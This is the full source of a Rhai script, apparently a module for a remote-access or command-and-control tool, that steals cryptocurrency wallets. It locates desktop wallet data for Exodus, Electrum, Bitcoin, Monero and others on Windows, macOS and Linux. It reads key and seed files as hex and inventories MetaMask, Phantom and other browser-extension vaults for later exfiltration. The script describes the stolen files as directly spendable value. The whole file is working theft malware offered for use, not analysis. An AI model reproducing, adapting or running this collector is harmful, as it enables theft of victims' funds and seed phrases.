// cred_wallets.rhai - cryptocurrency wallet collector.
//
// BLUF: locates desktop wallet installs and browser-extension vaults for
// the current user, captures the small key files (hex), and returns
// everything as one JSON document. Wallet files are directly spendable
// value; extension vaults (MetaMask, Phantom, ...) hold seed phrases and
// hot-wallet keys.
//
// Coverage:
// - Desktop: Exodus, Electrum, Electrum-LTC, Coinomi, Ledger Live,
// Binance, Coinbase, Atomic, Wasabi, Monero, GeroWallet, SubWallet,
// TokenPocket, TronLink, Litecoin, Dogecoin, Bitcoin
// - Browser-extension vaults: "Local Extension Settings" leveldb of
// Chrome, Brave and Edge profiles; every extension ID is listed and
// known wallet IDs are tagged by name
//
// Files are captured when they match a key-file name pattern and are
// 256 KiB or less (hex encoded). Larger files and the rest of the tree
// are listed with size only; bulk exfil uses the download job. Missing
// paths are reported as absent, never as errors.
//
// Note: walk loops live at script top level on purpose - the Rhai engine
// allows deeper expressions there than inside fn bodies.
//
// Usage:
// cred_wallets -> resolve the home directory from the environment
// cred_wallets <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let max_cap_bytes = 262144;      // 256 KiB per captured key file
let max_cap_files = 16;          // captured files per wallet
let max_list = 64;               // listed entries per wallet
let max_depth = 3;

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

// Key-file name patterns: wallet databases, seed stores, key exports.
fn is_key_file(name) {
    let ln = name.to_lower();
    if ln == "wallet.dat" || ln == "default_wallet" || ln == "seed.seco" { return true; }
    if ln.ends_with(".wallet") || ln.ends_with(".dat") || ln.ends_with(".seco") { return true; }
    if ln.ends_with(".keys") || ln.ends_with(".key") || ln.ends_with(".json") { return true; }
    if ln.contains("wallet") || ln.contains("seed") { return true; }
    return false;
}

// Known browser-extension wallet IDs -> display name.
fn ext_wallet_name(id) {
    let known = [
        ["nkbihfbeogaeaoehlefnkodbefgpgknn", "metamask"],
        ["bfnaelmomeimhlpmgjnjophhpkkoljpa", "phantom"],
        ["ibnejdfjmmkpcnlpebklmnkoeoihofec", "tronlink"],
        ["hnfanknocfeofbddgcijnmhnfnkdnaad", "coinbase_wallet"],
        ["aholpfdialjgjfhomihkjbmgjidlcdno", "exodus_web3"],
        ["acmacodkjbdgmoleebolmdjonilkdbch", "rabby"],
        ["dmkamcknogkgcdfhhbddcghachkejeap", "keplr"],
        ["fnjhmkhhmkbjkkabndcnnogagogbneec", "ronin"],
        ["jojhfeoedkpkglbfimdfabpdfjaoolaf", "polkadot_js"],
        ["kpfopkelmapcoipemfendmdcghnegimn", "sui_wallet"],
    ];
    for k in known {
        let kid = k[0];
        if id == kid { return k[1]; }
    }
    return "";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_wallets: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };
let local = if is_windows { env_or("LOCALAPPDATA", home + sep + "AppData" + sep + "Local") }
    else if is_mac { roaming }
    else { home + sep + ".local" + sep + "share" };

print_log("cred_wallets: probing desktop wallets (" + platform + ")");

// [tag, base ("roaming"|"local"|"home"), subpath] per platform.
let wallets = [];
if is_windows {
    wallets = [
        ["exodus",       "roaming", "Exodus"],
        ["electrum",     "roaming", "Electrum"],
        ["electrum_ltc", "roaming", "Electrum-LTC"],
        ["coinomi",      "local",   "Coinomi\\Coinomi"],
        ["ledger_live",  "roaming", "Ledger Live"],
        ["binance",      "roaming", "Binance"],
        ["coinbase",     "roaming", "Coinbase"],
        ["atomic",       "roaming", "atomic"],
        ["wasabi",       "roaming", "WalletWasabi\\Client\\Wallets"],
        ["monero",       "roaming", "Monero"],
        ["gerowallet",   "local",   "GeroWallet"],
        ["subwallet",    "local",   "SubWallet"],
        ["tokenpocket",  "local",   "TokenPocket"],
        ["tronlink",     "local",   "TronLink"],
        ["litecoin",     "roaming", "Litecoin"],
        ["dogecoin",     "roaming", "Dogecoin"],
        ["bitcoin",      "roaming", "Bitcoin"],
    ];
} else if is_mac {
    wallets = [
        ["exodus",       "roaming", "Exodus"],
        ["electrum",     "home",    ".electrum"],
        ["electrum_ltc", "home",    ".electrum-ltc"],
        ["atomic",       "roaming", "atomic"],
        ["monero",       "home",    "Monero"],
        ["litecoin",     "roaming", "Litecoin"],
        ["dogecoin",     "roaming", "Dogecoin"],
        ["bitcoin",      "roaming", "Bitcoin"],
    ];
} else {
    wallets = [
        ["exodus",       "roaming", "Exodus"],
        ["electrum",     "home",    ".electrum"],
        ["electrum_ltc", "home",    ".electrum-ltc"],
        ["atomic",       "roaming", "atomic"],
        ["wasabi",       "home",    ".walletwasabi" + sep + "client"],
        ["monero",       "home",    "Monero"],
        ["litecoin",     "home",    ".litecoin"],
        ["dogecoin",     "home",    ".dogecoin"],
        ["bitcoin",      "home",    ".bitcoin"],
    ];
}

let results = "[";
let wallets_present = 0;
let captured_total = 0;
for w in wallets {
    let wtag = w[0];
    let base = if w[1] == "roaming" { roaming } else if w[1] == "local" { local } else { home };
    let dir = base + sep + w[2];
    if internal_exists(dir) != "true" {
        if results != "[" { results += ","; }
        results += "{\"wallet\":\"" + wtag + "\",\"present\":false}";
        continue;
    }
    wallets_present += 1;

    // Bounded walk of the wallet tree (top level; see header note).
    let listing = "[";
    let captured = "[";
    let files = 0;
    let bytes = 0;
    let ncap = 0;
    let stack = [[dir, 0]];
    while stack.len() > 0 {
        let item = stack.pop();
        let d = item[0];
        let depth = item[1];
        let depth_next = depth + 1;
        let keep_walking = files < max_list;
        for e in ls_entries(d) {
            let ename = e[0];
            let eisdir = e[1];
            let esize = e[2];
            let full = d + sep + ename;
            if eisdir {
                if depth < max_depth && keep_walking { stack.push([full, depth_next]); }
                continue;
            }
            files += 1;
            bytes += esize;
            if files <= max_list {
                if listing != "[" { listing += ","; }
                listing += "{\"path\":\"" + esc(full) + "\",\"size\":" + esize + "}";
            }
            if ncap < max_cap_files && esize > 0 && esize <= max_cap_bytes && is_key_file(ename) {
                let hex = internal_read_bytes(full);
                if !hex.starts_with("Error:") {
                    ncap += 1;
                    if captured != "[" { captured += ","; }
                    captured += "{\"path\":\"" + esc(full) + "\",\"size\":" + esize +
                                ",\"encoding\":\"hex\",\"data\":\"" + hex + "\"}";
                }
            }
        }
    }
    listing += "]";
    captured += "]";
    captured_total += ncap;
    if results != "[" { results += ","; }
    results += "{\"wallet\":\"" + wtag + "\",\"present\":true,\"path\":\"" + esc(dir) +
               "\",\"files\":" + files + ",\"bytes\":" + bytes +
               ",\"captured_files\":" + ncap +
               ",\"captured\":" + captured + ",\"listing\":" + listing + "}";
}
results += "]";

// ── Browser-extension vaults ───────────────────────────────────────────
// Chrome / Brave / Edge user-data roots per platform.
let browser_roots = [];
if is_windows {
    browser_roots = [
        ["chrome", local + sep + "Google" + sep + "Chrome" + sep + "User Data"],
        ["brave",  local + sep + "BraveSoftware" + sep + "Brave-Browser" + sep + "User Data"],
        ["edge",   local + sep + "Microsoft" + sep + "Edge" + sep + "User Data"],
    ];
} else if is_mac {
    browser_roots = [
        ["chrome", roaming + sep + "Google" + sep + "Chrome"],
        ["brave",  roaming + sep + "BraveSoftware" + sep + "Brave-Browser"],
        ["edge",   roaming + sep + "Microsoft Edge"],
    ];
} else {
    browser_roots = [
        ["chrome", roaming + sep + "google-chrome"],
        ["brave",  roaming + sep + "BraveSoftware" + sep + "Brave-Browser"],
        ["edge",   roaming + sep + "microsoft-edge"],
    ];
}

let ext_json = "[";
let ext_total = 0;
let ext_known = 0;
for b in browser_roots {
    let bname = b[0];
    let broot = b[1];
    // Profiles: Default + Profile *.
    for e in ls_entries(broot) {
        let eisdir = e[1];
        let prof = e[0];
        if !eisdir { continue; }
        if prof != "Default" && !prof.starts_with("Profile ") { continue; }
        let ext_root = broot + sep + prof + sep + "Local Extension Settings";
        if internal_exists(ext_root) != "true" { continue; }
        let vaults = "[";
        let count = 0;
        let known = 0;
        for v in ls_entries(ext_root) {
            let visdir = v[1];
            let vid = v[0];
            if !visdir { continue; }
            count += 1;
            let wname = ext_wallet_name(vid);
            if wname != "" { known += 1; }
            // Vault size = sum of its leveldb files.
            let vbytes = 0;
            for f in ls_entries(ext_root + sep + vid) {
                let fisdir = f[1];
                if !fisdir { vbytes += f[2]; }
            }
            if vaults != "[" { vaults += ","; }
            vaults += "{\"id\":\"" + esc(vid) + "\",\"bytes\":" + vbytes;
            if wname != "" { vaults += ",\"wallet\":\"" + wname + "\""; }
            vaults += ",\"note\":\"leveldb vault; exfil via download job and parse offline\"}";
        }
        vaults += "]";
        if count == 0 { continue; }
        ext_total += count;
        ext_known += known;
        if ext_json != "[" { ext_json += ","; }
        ext_json += "{\"browser\":\"" + bname + "\",\"profile\":\"" + esc(prof) +
                    "\",\"vaults\":" + count + ",\"known_wallets\":" + known +
                    ",\"extensions\":" + vaults + "}";
    }
}
ext_json += "]";

print_log("cred_wallets: " + wallets_present + " desktop wallet(s), " + ext_total +
          " extension vault(s) (" + ext_known + " known)");
return "{\"source\":\"wallets\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"wallets_present\":" + wallets_present +
       ",\"captured_files_total\":" + captured_total +
       ",\"desktop_wallets\":" + results +
       ",\"extension_vaults\":" + ext_json + "}";
